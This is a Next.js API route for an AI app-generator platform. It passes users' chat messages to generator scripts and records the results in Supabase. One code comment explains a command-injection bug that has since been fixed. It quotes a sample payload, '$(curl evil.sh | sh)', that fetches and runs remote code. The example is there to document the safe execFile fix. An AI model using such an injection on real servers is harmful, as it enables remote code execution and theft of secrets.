import { NextResponse } from 'next/server';
import { execFile as execFileCb } from 'child_process';
import { promisify } from 'util';
import path from 'path';
import { createClient } from '@/lib/supabase/server';

const execFile = promisify(execFileCb);
const GENERATOR_DIR = path.join(process.cwd(), '..', 'generator');

type ChatMsg = { role: 'user' | 'ai'; text: string };

// execFile, NOT exec: exec runs the command through a shell, and this used to
// build a shell string with the user's chat message interpolated into it,
// escaping only double quotes. Inside a double-quoted shell string `$(...)`
// and backticks still execute, so a chat message like
//   make me an app $(curl evil.sh | sh)
// ran arbitrary commands on the server as whatever user owns this process -
// i.e. full access to generator/.env (Gemini key, both Supabase connection
// strings, the EAS token). Verified exploitable before fixing. execFile takes
// an argv array and spawns the binary directly, so nothing in `message` is
// ever parsed as shell syntax. The APK route already did it this way.
//
// Async (not the *Sync variants) on purpose: the sync ones block Node's whole
// event loop for the subprocess duration, which also blocks every other
// request this server would handle concurrently - including the
// progress-polling GET /api/projects/[slug]/progress the frontend needs to
// show "코드를 작성하고 있어요..." while this runs. Those polls used to just
// queue up behind this call and only run once it finished, which made the
// progress indicator (and the landing->split transition keyed off it) useless
// in a real browser even though CLI testing never revealed it.
async function runGeneratorScript(script: string, slug: string, message: string): Promise<Record<string, unknown>> {
  const { stdout } = await execFile('node', [script, slug, message, '--json'], {
    cwd: GENERATOR_DIR,
    encoding: 'utf8',
    maxBuffer: 1024 * 1024 * 50,
  });
  const resultLine = stdout.split('\n').find((line) => line.startsWith('RESULT_JSON:'));
  if (!resultLine) throw new Error('No RESULT_JSON from ' + script + ':\n' + stdout);
  return JSON.parse(resultLine.slice('RESULT_JSON:'.length));
}

export async function POST(request: Request, { params }: { params: Promise<{ slug: string }> }) {
  const { slug } = await params;
  const { message } = await request.json();

  const supabase = await createClient();
  const { data: userData } = await supabase.auth.getUser();
  if (!userData.user) return NextResponse.json({ error: 'Not signed in' }, { status: 401 });

  const { data: project } = await supabase.from('platform_projects').select('*').eq('slug', slug).single();
  if (!project) return NextResponse.json({ error: 'Project not found' }, { status: 404 });

  const existingMessages = (project.messages ?? []) as ChatMsg[];

  // V0.2: a finished project can now be modified (generator/modify.js),
  // not just the initial generation (generator/analyze.js). Projects mid-APK
  // build or that failed generation entirely have no safe target to modify.
  const MODIFIABLE_STATUSES = ['ready', 'ready_with_apk'];
  const BLOCKED_STATUSES = ['failed', 'building_apk', 'apk_failed'];

  if (BLOCKED_STATUSES.includes(project.status)) {
    return NextResponse.json({
      type: 'unsupported',
      message:
        project.status === 'failed'
          ? '이 프로젝트는 생성에 실패해서 수정할 대상이 없습니다. 새 프로젝트로 다시 시도해주세요.'
          : 'APK 빌드가 진행 중이라 지금은 수정할 수 없습니다. 빌드가 끝난 후 다시 시도해주세요.',
    });
  }

  // Freeform (experimental, generator/freeform-analyze.js -> freeform.js) is
  // a completely separate path from the template pipeline - no modification
  // support yet (modify.js assumes the template's types/services/screen
  // file layout, which freeform output doesn't follow). See ROADMAP.md.
  // Unlike the old single-shot version, freeform now has its own discovery
  // conversation (freeform-analyze.js) before any code gets generated - it
  // only calls freeform.js once the conversation resolves what the app
  // actually needs (including whether it needs auth at all).
  if (project.mode === 'freeform') {
    if (MODIFIABLE_STATUSES.includes(project.status)) {
      return NextResponse.json({
        type: 'unsupported',
        message: '프리폼으로 만든 앱은 아직 수정 기능을 지원하지 않습니다. 생성까지만 지원돼요.',
      });
    }

    const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }];
    try {
      const result = await runGeneratorScript('freeform-analyze.js', slug, message);

      if (result.type === 'question') {
        messages.push({ role: 'ai', text: result.question as string });
        await supabase.from('platform_projects').update({ status: 'chatting', messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'question', question: result.question });
      }

      // type === 'freeform_discovery_complete'
      const generateOk = result.generateOk as boolean;
      if (!generateOk) {
        messages.push({ role: 'ai', text: '생성에 실패했습니다. 다른 설명으로 다시 시도해보세요.' });
        // last_error is a diagnosis-only side channel (never shown to the
        // user directly) - freeform's creative generation step can fail
        // non-deterministically (e.g. a large/complex app's JSON response
        // gets truncated or malformed), and without this, reproducing a
        // failure means digging through the DB by hand every time.
        await supabase
          .from('platform_projects')
          .update({ status: 'failed', messages, progress_stage: null, last_error: (result.error as string) || null })
          .eq('slug', slug);
        return NextResponse.json({
          type: 'spec',
          generateOk: false,
          note: '생성에 실패했습니다.',
          appName: project.app_name,
          error: (result.error as string) || '',
        });
      }

      const note = (result.note as string) || '앱이 생성됐습니다.';
      messages.push({ role: 'ai', text: note });
      const appName = project.app_name || (result.appName as string);
      await supabase.from('platform_projects').update({ app_name: appName, status: 'ready', messages, progress_stage: null, last_error: null }).eq('slug', slug);
      return NextResponse.json({ type: 'spec', appName, note, generateOk: true });
    } catch (err) {
      const e = err as { stdout?: string; message: string };
      const errorText = (e.stdout || e.message || '').toString().slice(-2000);
      messages.push({ role: 'ai', text: '생성에 실패했습니다. 다른 설명으로 다시 시도해보세요.' });
      await supabase
        .from('platform_projects')
        .update({ status: 'failed', messages, progress_stage: null, last_error: errorText })
        .eq('slug', slug);
      return NextResponse.json({
        type: 'spec',
        generateOk: false,
        note: '생성에 실패했습니다.',
        appName: project.app_name,
        error: errorText,
      });
    }
  }

  try {
    if (MODIFIABLE_STATUSES.includes(project.status)) {
      const result = await runGeneratorScript('modify.js', slug, message);
      const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }];

      if (result.type === 'declined') {
        messages.push({ role: 'ai', text: result.reason as string });
        await supabase.from('platform_projects').update({ messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'declined', message: result.reason });
      }
      if (result.type === 'rolled_back') {
        messages.push({ role: 'ai', text: result.message as string });
        await supabase.from('platform_projects').update({ messages, progress_stage: null }).eq('slug', slug);
        return NextResponse.json({ type: 'rolled_back', message: result.message });
      }
      // type === 'applied'
      messages.push({ role: 'ai', text: result.note as string });
      // Bump the preview's cache-busting token so the iframe reloads the
      // freshly rebuilt static export instead of a stale cached version.
      const previewVersion = (project.preview_version ?? 0) + 1;
      await supabase.from('platform_projects').update({ messages, preview_version: previewVersion, progress_stage: null }).eq('slug', slug);
      return NextResponse.json({ type: 'modified', note: result.note, previewVersion });
    }

    // Not yet generated - normal requirement-analysis flow.
    const result = await runGeneratorScript('analyze.js', slug, message);

    if (result.type === 'question') {
      const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }, { role: 'ai', text: result.question as string }];
      await supabase.from('platform_projects').update({ status: 'chatting', messages, progress_stage: null }).eq('slug', slug);
      return NextResponse.json({ type: 'question', question: result.question });
    }

    // type === 'spec'
    const spec = result.spec as { appName: string };
    const generateOk = result.generateOk as boolean;
    const aiText = (result.note as string) || (generateOk ? '앱이 생성됐습니다.' : '생성 중 오류가 발생했습니다.');
    const messages: ChatMsg[] = [...existingMessages, { role: 'user', text: message }, { role: 'ai', text: aiText }];
    // Don't clobber a name the user picked at project creation (see PROBLEM.md
    // #2 "새 프로젝트" naming) - only fall back to the AI's name if none was set.
    const appName = project.app_name || spec.appName;
    await supabase
      .from('platform_projects')
      .update({ app_name: appName, spec, status: generateOk ? 'ready' : 'failed', messages, progress_stage: null })
      .eq('slug', slug);

    return NextResponse.json({ type: 'spec', spec, appName, note: result.note, generateOk });
  } catch (err) {
    const e = err as { stdout?: string; message: string };
    return NextResponse.json({ error: e.stdout || e.message }, { status: 500 });
  }
}
